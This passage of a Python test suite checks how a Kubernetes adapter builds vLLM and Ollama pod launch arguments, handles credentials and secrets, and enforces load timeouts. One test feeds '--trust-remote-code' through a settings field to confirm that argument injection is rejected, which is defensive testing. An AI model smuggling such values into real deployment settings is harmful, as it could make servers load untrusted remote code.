                        ("--max-num-seqs", "64"), ("--kv-cache-dtype", "fp8")]:
        assert args[args.index(flag) + 1] == value
    assert "--enforce-eager" in args and "--trust-remote-code" in args


@pytest.mark.asyncio
@pytest.mark.parametrize("enabled", [True, False])
async def test_vllm_batch_and_prefix_controls_reach_the_pod(monkeypatch, enabled):
    args = await _vllm_args_for(monkeypatch, enable_prefix_caching=enabled, max_num_batched_tokens=4096)
    assert args[args.index("--max-num-batched-tokens") + 1] == "4096"
    assert ("--enable-prefix-caching" in args) is enabled
    assert ("--no-enable-prefix-caching" in args) is not enabled


@pytest.mark.asyncio
async def test_pinned_vllm_pod_uses_the_same_revision_for_all_files(monkeypatch):
    sha = "abcd" * 10
    args = await _vllm_args_for(monkeypatch, revision=sha, model_id="hf://org/model")
    assert args[0] == "org/model"
    for flag in ("--revision", "--tokenizer-revision", "--code-revision"):
        assert args.count(flag) == 1
        assert args[args.index(flag) + 1] == sha
    with pytest.raises(ValueError, match="revision"):
        await _vllm_args_for(monkeypatch, revision="main")
    with pytest.raises(ValueError, match="standard entrypoint"):
        await _vllm_args_for(monkeypatch, revision=sha, cmd=["serve"])


@pytest.mark.asyncio
async def test_the_older_gpu_util_name_reaches_the_pod(monkeypatch):
    args = await _vllm_args_for(monkeypatch, gpu_util=0.7)
    assert args[args.index("--gpu-memory-utilization") + 1] == "0.7"


@pytest.mark.asyncio
async def test_unset_vllm_settings_use_the_default_launch_args(monkeypatch):
    args = await _vllm_args_for(monkeypatch, dtype="auto", enforce_eager=False, quantization="")
    assert args == ["Qwen/Qwen2.5-0.5B-Instruct", "--served-model-name",
                    "Qwen/Qwen2.5-0.5B-Instruct", "--host", "0.0.0.0", "--port", "8000",
                    "--shutdown-timeout", "90"]


@pytest.mark.asyncio
async def test_a_bad_vllm_setting_never_becomes_a_flag(monkeypatch):
    args = await _vllm_args_for(monkeypatch, dtype="--trust-remote-code", gpu_memory_utilization=9)
    assert "--trust-remote-code" not in args and "--gpu-memory-utilization" not in args


@pytest.mark.asyncio
async def test_max_model_len_is_held_to_the_models_context_on_kubernetes(monkeypatch):
    async def _fetch(model_id, hf_token=None):
        return 2048

    monkeypatch.setattr(
        "orchestration.models.model_deployment.preflight.fetch_native_max_len", _fetch,
    )
    args = await _vllm_args_for(monkeypatch, max_model_len=8192)
    assert args[args.index("--max-model-len") + 1] == "2048"


@pytest.mark.asyncio
async def test_settings_vllm_has_no_flag_for_do_not_stop_it_starting(monkeypatch):
    """The nested block can hold other engines' knobs; vLLM exits on an unknown flag."""
    args = await _vllm_args_for(monkeypatch, config={
        "max_batch_size": 8, "max_input_length": 1024, "max_total_tokens": 2048,
        "tensor_parallel_size": 2,
    })
    assert not {"--max-batch-size", "--max-input-length", "--max-total-tokens"} & set(args)
    assert args[args.index("--tensor-parallel-size") + 1] == "2"


@pytest.mark.asyncio
async def test_the_models_limit_is_not_a_flag_on_kubernetes(monkeypatch):
    """A blank form leaves the length to vLLM, which derives it from the model."""
    async def _fetch(model_id, hf_token=None):
        return 2048

    monkeypatch.setattr(
        "orchestration.models.model_deployment.preflight.fetch_native_max_len", _fetch,
    )
    args = await _vllm_args_for(monkeypatch)
    assert "--max-model-len" not in args and "--native-max-model-len" not in args


@pytest.mark.asyncio
async def test_vllm_uses_gateway_key_and_keeps_credentials_out_of_workload(monkeypatch):
    import json

    from inference.core.providers import get_adapter
    from inference.core.worker_routing import provider_auth
    from orchestration.models.model_deployment.direct_provision import _build_metadata

    monkeypatch.setenv("INTERNAL_API_KEY", "never-forward-this")
    row = _dashboard_row("vllm", "org/model", env={"HF_TOKEN": "hf_test_private"})
    adapter = _adapter()
    adapter.core.read_namespaced_service.return_value = _service(port=8000)
    spec = await adapter.provision_node(
        provider_resource_id="node", pool_id="p1", metadata=_build_metadata(row),
    )
    auth, _ = provider_auth({"configuration": json.loads(row["configuration"])}, "vllm")
    env = _env_of(adapter)
    assert auth and get_adapter("vllm").get_headers(auth)["Authorization"] == (
        "Bearer " + env["VLLM_API_KEY"]
    )
    assert env["HF_TOKEN"] == "hf_test_private"
    assert "never-forward-this" not in str(env)
    for value in (auth, env["HF_TOKEN"]):
        assert value not in str(_workload_of(adapter)) + str(spec)
    secret = adapter.core.create_namespaced_secret.call_args.kwargs["body"]
    assert secret.immutable
    assert secret.metadata.owner_references[0].uid == "service-uid"
    await adapter.deprovision_node(provider_instance_id=spec["provider_instance_id"])
    adapter.core.delete_namespaced_secret.assert_called_once_with(
        name=secret.metadata.name, namespace=adapter.core.create_namespaced_secret.call_args.kwargs["namespace"],
    )


@pytest.mark.asyncio
@pytest.mark.parametrize("step", ["secret", "workload"])
async def test_provision_failure_removes_only_new_secrets(step):
    adapter = _adapter()
    if step == "secret":
        adapter.core.create_namespaced_secret.side_effect = RuntimeError("echoed-token")
    else:
        adapter.apps.create_namespaced_stateful_set.side_effect = RuntimeError("refused")
    with pytest.raises(RuntimeError) as exc:
        await adapter.provision_node(
            provider_resource_id="node", pool_id="p1", metadata=_vllm_metadata(),
        )
    assert "echoed-token" not in str(exc.value)
    adapter.core.delete_namespaced_service.assert_called_once()
    if step == "secret":
        adapter.apps.create_namespaced_stateful_set.assert_not_called()
        adapter.core.delete_namespaced_secret.assert_not_called()
    else:
        adapter.core.delete_namespaced_secret.assert_called_once()


@pytest.mark.asyncio
@pytest.mark.parametrize("settings,match", [
    ({"api_key": None}, "deployment API key"),
    ({"api_key": " "}, "deployment API key"),
    ({"env": {"VLLM_API_KEY": "other"}}, "deployment API key"),
    ({"cmd": ["--api-key=other"]}, "deployment API key"),
    ({"image": "registry.example/team/custom:v1", "env": {"HF_TOKEN": "private"}}, "exact image"),
])
async def test_vllm_blocks_insecure_credentials_before_creation(monkeypatch, settings, match):
    monkeypatch.setenv("K8S_ALLOWED_IMAGES", "registry.example/")
    adapter = _adapter()
    with pytest.raises(ValueError, match=match):
        await adapter.provision_node(
            provider_resource_id="node", pool_id="p1", metadata=_vllm_metadata(**settings),
        )
    adapter.core.create_namespaced_service.assert_not_called()


@pytest.mark.asyncio
@pytest.mark.parametrize("seconds", [60, 3600, 21600])
@pytest.mark.parametrize("engine", ["vllm", "ollama"])
async def test_controller_and_startup_probe_share_load_budget(monkeypatch, seconds, engine):
    monkeypatch.setenv("K8S_MODEL_LOAD_TIMEOUT_SECONDS", str(seconds))
    adapter = _adapter()
    adapter.core.read_namespaced_service.return_value = _service()
    await adapter.provision_node(
        provider_resource_id="node", pool_id="p1",
        metadata=_vllm_metadata() if engine == "vllm" else _metadata(model_id="qwen2:0.5b"),
    )
    probe = _container_of(adapter).startup_probe
    assert adapter.get_capabilities().readiness_timeout_seconds == seconds
    assert probe.failure_threshold * probe.period_seconds == seconds
    adapter.apps.read_namespaced_stateful_set.return_value.status.ready_replicas = 0
    adapter.core.list_namespaced_pod.return_value.items = []
    _fast_clock(monkeypatch, seconds_per_poll=seconds)
    with pytest.raises(RuntimeError, match=f"within {seconds}s"):
        await adapter.wait_for_ready(provider_instance_id="dep-1")


@pytest.mark.parametrize("raw", ["-1", "0", "61", "21610", "invalid"])
def test_model_load_budget_is_bounded(monkeypatch, raw):
    monkeypatch.setenv("K8S_MODEL_LOAD_TIMEOUT_SECONDS", raw)
    with pytest.raises(ValueError, match="K8S_MODEL_LOAD_TIMEOUT_SECONDS"):
        KubernetesAdapter.get_capabilities()


@pytest.mark.asyncio
async def test_missing_runtime_image_fails_before_creating_cluster_resources(monkeypatch):
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    adapter = _adapter()
    with pytest.raises(ValueError, match="recipe with an engine image"):
        await adapter.provision_node(
            provider_resource_id="node-1", pool_id="p1",
            metadata=_metadata(engine="site-only-engine", image=None, model_id="sample"),
        )
    adapter.apps.create_namespaced_stateful_set.assert_not_called()
    adapter.core.create_namespaced_service.assert_not_called()
